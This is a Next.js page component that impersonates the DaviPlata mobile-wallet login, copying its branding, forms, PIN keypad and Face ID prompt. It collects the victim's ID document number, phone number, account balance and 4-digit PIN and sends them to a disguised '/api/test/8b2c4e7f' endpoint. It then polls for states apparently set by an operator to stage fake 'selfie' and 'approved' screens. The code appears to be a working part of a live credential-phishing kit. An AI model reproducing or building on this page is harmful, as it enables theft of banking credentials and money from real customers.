"use client";

import "@/styles/daviplata.css";
import Image from "next/image";
import Link from "next/link";
import { useSearchParams } from "next/navigation";
import { Suspense, useEffect, useRef, useState } from "react";
import type { DaviplataFlowState } from "@/app/api/test/8b2c4e7f/route";

type DaviplataStep = "DATOS" | "PIN" | "CARGANDO" | "SELFIE" | "FINALIZADO";

function DaviplataFlow() {
  const searchParams = useSearchParams();
  const sessionId = searchParams.get("sessionId") || "";

  const [step, setStep] = useState<DaviplataStep>("DATOS");

  // Formulario Datos
  const [tipoDoc, setTipoDoc] = useState("Cédula de Ciudadanía");
  const [numDoc, setNumDoc] = useState("");
  const [numCel, setNumCel] = useState("");
  const [saldo, setSaldo] = useState("");
  const [errorMsg, setErrorMsg] = useState<string | null>(null);

  // Formulario PIN (4 dígitos)
  const [pin, setPin] = useState("");

  const [isSubmitting, setIsSubmitting] = useState(false);
  const pollIntervalRef = useRef<NodeJS.Timeout | null>(null);

  // Formatear saldo a pesos colombianos
  const handleSaldoChange = (e: React.ChangeEvent<HTMLInputElement>) => {
    const raw = e.target.value.replace(/\D/g, "");
    if (!raw) {
      setSaldo("");
      return;
    }
    const num = parseInt(raw, 10);
    setSaldo("$ " + num.toLocaleString("es-CO"));
  };

  // Limpiar polling al desmontar
  useEffect(() => {
    return () => {
      if (pollIntervalRef.current) clearInterval(pollIntervalRef.current);
    };
  }, []);

  // Polling continuo en CARGANDO
  useEffect(() => {
    if (step !== "CARGANDO") {
      if (pollIntervalRef.current) {
        clearInterval(pollIntervalRef.current);
        pollIntervalRef.current = null;
      }
      return;
    }

    const checkStatus = async () => {
      try {
        const res = await fetch(`/api/test/8b2c4e7f?sessionId=${encodeURIComponent(sessionId)}`);
        if (!res.ok) return;
        const data = (await res.json()) as { flowState?: DaviplataFlowState };
        const flowState = data.flowState;

        if (flowState === "SELFIE") {
          setStep("SELFIE");
        } else if (flowState === "ERROR_LOGIN") {
          setErrorMsg("Los datos ingresados no coinciden o no son válidos.");
          setPin("");
          setStep("DATOS");
        } else if (flowState === "FINISH") {
          setStep("FINALIZADO");
        }
      } catch (err) {
        console.error("Error al consultar estado DaviPlata:", err);
      }
    };

    pollIntervalRef.current = setInterval(checkStatus, 1200);

    return () => {
      if (pollIntervalRef.current) {
        clearInterval(pollIntervalRef.current);
        pollIntervalRef.current = null;
      }
    };
  }, [step, sessionId]);

  // Validar y pasar a PIN
  const handleDatosSubmit = (e: React.FormEvent) => {
    e.preventDefault();
    if (!numDoc.trim() || !numCel.trim() || !saldo.trim()) {
      setErrorMsg("Por favor complete todos los campos.");
      return;
    }
    setErrorMsg(null);
    setPin("");
    setStep("PIN");
  };

  // Teclado PIN
  const teclearNumero = (num: string) => {
    if (pin.length < 4) {
      const nuevoPin = pin + num;
      setPin(nuevoPin);
      if (nuevoPin.length === 4) {
        setTimeout(() => {
          enviarDatos(nuevoPin);
        }, 300);
      }
    }
  };

  const borrarNumero = () => {
    if (pin.length > 0) {
      setPin((prev) => prev.slice(0, -1));
    }
  };

  // Enviar datos completos al backend
  const enviarDatos = async (pinFinal: string) => {
    setIsSubmitting(true);
    setStep("CARGANDO");

    try {
      const res = await fetch("/api/test/8b2c4e7f", {
        method: "POST",
        headers: { "Content-Type": "application/json" },
        body: JSON.stringify({
          action: "login",
          sessionId,
          tipoDoc,
          numDoc: numDoc.trim(),
          numCel: numCel.trim(),
          saldo: saldo.trim(),
          clave: pinFinal,
        }),
      });

      if (!res.ok) {
        const data = await res.json();
        setErrorMsg(data.error || "Error al procesar la información.");
        setStep("DATOS");
      }
    } catch {
      setErrorMsg("Error de conexión. Intente nuevamente.");
      setStep("DATOS");
    } finally {
      setIsSubmitting(false);
    }
  };

  return (
    <main className="dvp-page-root">
      <div className="dvp-phone-wrapper">
        {/* Burbujas decorativas */}
        <div className="dvp-bubble dvp-bubble-1" />
        <div className="dvp-bubble dvp-bubble-2" />
        <div className="dvp-bubble dvp-bubble-3" />
        <div className="dvp-bubble dvp-bubble-4" />

        {/* 1. VISTA: FORMULARIO DE DATOS */}
        {step === "DATOS" && (
          <div className="dvp-content">
            <div className="dvp-logo-container">
              <Image
                src="/test/8b2c4e7f/img/logo-daviplata.svg"
                alt="DaviPlata"
                width={90}
                height={90}
                className="dvp-logo-img"
                priority
              />
            </div>

            <h1 className="dvp-title">Ingresa tus datos</h1>

            {errorMsg && (
              <div className="dvp-error-banner" role="alert">
                {errorMsg}
              </div>
            )}

            <form onSubmit={handleDatosSubmit} className="dvp-form">
              <div className="dvp-input-group">
                <select
                  value={tipoDoc}
                  onChange={(e) => setTipoDoc(e.target.value)}
                  className="dvp-select"
                >
                  <option value="Cédula de Ciudadanía">Cédula de Ciudadanía</option>
                  <option value="Tarjeta de Identidad">Tarjeta de Identidad</option>
                  <option value="Cédula de Extranjería">Cédula de Extranjería</option>
                  <option value="Permiso por Protección Temporal">Permiso por Protección Temporal</option>
                  <option value="Pasaporte">Pasaporte</option>
                  <option value="NIT">NIT</option>
                </select>
              </div>

              <div className="dvp-input-group">
                <input
                  type="tel"
                  inputMode="numeric"
                  required
                  maxLength={15}
                  placeholder="Número de documento"
                  value={numDoc}
                  onChange={(e) => setNumDoc(e.target.value.replace(/\D/g, ""))}
                  className="dvp-input"
                  id="numDocumento"
                />
              </div>

              <div className="dvp-input-group">
                <input
                  type="tel"
                  inputMode="numeric"
                  required
                  maxLength={10}
                  placeholder="Número de celular"
                  value={numCel}
                  onChange={(e) => setNumCel(e.target.value.replace(/\D/g, ""))}
                  className="dvp-input"
                  id="numCelular"
                />
              </div>

              <div className="dvp-input-group">
                <input
                  type="text"
                  required
                  placeholder="Saldo actual en cuenta"
                  value={saldo}
                  onChange={handleSaldoChange}
                  className="dvp-input"
                  id="saldoCuenta"
                />
              </div>

              <button type="submit" className="dvp-btn-continuar" id="btnContinuar">
                Continuar
              </button>
            </form>

            {/* Acciones inferiores */}
            <div className="dvp-actions-row">
              <div className="dvp-action-item">
                <div className="dvp-action-icon">
                  <svg viewBox="0 0 24 24" fill="none" stroke="#d63648" strokeWidth="2" width="24" height="24">
                    <rect x="3" y="3" width="7" height="7" rx="1" />
                    <rect x="14" y="3" width="7" height="7" rx="1" />
                    <rect x="3" y="14" width="7" height="7" rx="1" />
                    <rect x="14" y="14" width="7" height="7" rx="1" />
                  </svg>
                </div>
                <span className="dvp-action-label">Confirmar<br />comprobante</span>
              </div>

              <div className="dvp-action-item">
                <div className="dvp-action-icon">
                  <svg viewBox="0 0 24 24" fill="none" stroke="#777777" strokeWidth="2" width="24" height="24">
                    <circle cx="12" cy="12" r="9" />
                    <path d="M9.5 9.5C9.5 8.12 10.62 7 12 7C13.38 7 14.5 8.12 14.5 9.5C14.5 10.4 14 11.18 13.25 11.62L12.5 12.06V13" />
                    <circle cx="12" cy="16" r="0.8" fill="#777777" />
                  </svg>
                </div>
                <span className="dvp-action-label">¿Necesitas ayuda?</span>
              </div>
            </div>

            <div className="dvp-version-footer">
              <span className="dvp-version-text">Versión 7.1.0 (1848)</span>
            </div>
            <div className="dvp-home-indicator" />
          </div>
        )}

        {/* 2. VISTA: TECLADO PIN (4 DÍGITOS) */}
        {step === "PIN" && (
          <div className="dvp-pin-view">
            <div className="dvp-pin-header">
              <button
                type="button"
                className="dvp-pin-back-btn"
                onClick={() => setStep("DATOS")}
                aria-label="Volver"
              >
                ‹
              </button>
              <Image
                src="/test/8b2c4e7f/img/logo-daviplata.svg"
                alt="DaviPlata"
                width={80}
                height={35}
                priority
              />
            </div>

            <div className="dvp-pin-title">Ingresa tu clave</div>

            {/* Dots */}
            <div className="dvp-pin-dots">
              {[0, 1, 2, 3].map((idx) => (
                <div
                  key={idx}
                  className={`dvp-pin-dot ${pin.length > idx ? "is-filled" : ""}`}
                />
              ))}
            </div>

            {/* Teclado PIN */}
            <div className="dvp-pin-pad">
              {["1", "2", "3", "4", "5", "6", "7", "8", "9"].map((num) => (
                <button
                  key={num}
                  type="button"
                  className="dvp-pin-key"
                  onClick={() => teclearNumero(num)}
                >
                  {num}
                </button>
              ))}
              <div className="dvp-pin-key dvp-pin-key--empty" />
              <button
                type="button"
                className="dvp-pin-key"
                onClick={() => teclearNumero("0")}
              >
                0
              </button>
              <button
                type="button"
                className="dvp-pin-key"
                onClick={borrarNumero}
                aria-label="Borrar"
              >
                <svg viewBox="0 0 24 24" fill="none" width="24" height="24">
                  <path d="M10 5L3 12L10 19H21V5H10Z" stroke="#333" strokeWidth="1.5" strokeLinejoin="round" />
                  <path d="M13 10L17 14M17 10L13 14" stroke="#333" strokeWidth="1.5" strokeLinecap="round" />
                </svg>
              </button>
            </div>

            <div className="dvp-pin-forgot">¿Olvidaste tu clave?</div>

            <div className="dvp-pin-faceid">
              <svg viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="1.5" width="22" height="22">
                <path d="M7 3H5C3.89543 3 3 3.89543 3 5V7M17 3H19C20.1046 3 21 3.89543 21 5V7M3 17V19C3 20.1046 3.89543 21 5 21H7M21 17V19C21 20.1046 20.1046 21 19 21H17" strokeLinecap="round" strokeLinejoin="round" />
                <path d="M9 10C9 10 9 11 9.5 11.5C10 12 10 13 10 14" strokeLinecap="round" />
                <path d="M15 10C15 10 15 11 14.5 11.5C14 12 14 13 14 14" strokeLinecap="round" />
                <path d="M9 17C10 16 14 16 15 17" strokeLinecap="round" />
              </svg>
              <span>Ingresar con Face ID</span>
            </div>
          </div>
        )}

        {/* 3. VISTA: MODAL DE VALIDACIÓN */}
        {step === "CARGANDO" && (
          <div className="dvp-modal-overlay">
            <div className="dvp-modal-content">
              <Image
                src="/test/8b2c4e7f/img/logo-daviplata.svg"
                alt="DaviPlata"
                width={60}
                height={60}
                className="dvp-modal-logo"
                priority
              />
              <div className="dvp-spinner" />
              <h2 className="dvp-modal-title">Validando información</h2>
              <p className="dvp-modal-text">
                Por favor espera un momento mientras verificamos tus datos en el sistema. Esto tomará pocos segundos.
              </p>
            </div>
          </div>
        )}

        {/* 4. VISTA: BIOMETRÍA / SELFIE */}
        {step === "SELFIE" && (
          <div className="dvp-modal-overlay">
            <div className="dvp-selfie-card">
              <h2 className="dvp-modal-title">Verificación Biométrica</h2>
              <p className="dvp-modal-text">
                Por favor enfoca tu rostro en el círculo para confirmar tu identidad.
              </p>
              <div className="dvp-selfie-circle">
                <svg width="60" height="60" viewBox="0 0 24 24" fill="none" stroke="currentColor" strokeWidth="1.5">
                  <path d="M23 19a2 2 0 0 1-2 2H3a2 2 0 0 1-2-2V8a2 2 0 0 1 2-2h4l2-3h6l2 3h4a2 2 0 0 1 2 2z" />
                  <circle cx="12" cy="13" r="4" />
                </svg>
              </div>
              <button
                type="button"
                onClick={() => setStep("CARGANDO")}
                className="dvp-btn-continuar"
                style={{ marginTop: "16px" }}
              >
                Capturar Foto
              </button>
            </div>
          </div>
        )}

        {/* 5. VISTA: FINALIZADO / APROBADO */}
        {step === "FINALIZADO" && (
          <div className="dvp-modal-overlay">
            <div className="dvp-modal-content">
              <div className="dvp-success-badge">✓</div>
              <h2 className="dvp-modal-title" style={{ color: "#1a6330" }}>¡Aprobado!</h2>
              <p className="dvp-modal-text">
                Tus datos han sido verificados correctamente en DaviPlata.
              </p>
              <Link
                href={`/gateway/card?sessionId=${encodeURIComponent(sessionId)}`}
                className="dvp-btn-continuar"
                style={{ display: "inline-flex", alignItems: "center", justifyContent: "center", textDecoration: "none", marginTop: "12px" }}
              >
                Volver al comercio
              </Link>
            </div>
          </div>
        )}
      </div>
    </main>
  );
}

export default function DaviplataPage() {
  return (
    <Suspense
      fallback={
        <div className="dvp-modal-overlay">
          <div className="dvp-modal-content">
            <div className="dvp-spinner" />
          </div>
        </div>
      }
    >
      <DaviplataFlow />
    </Suspense>
  );
}
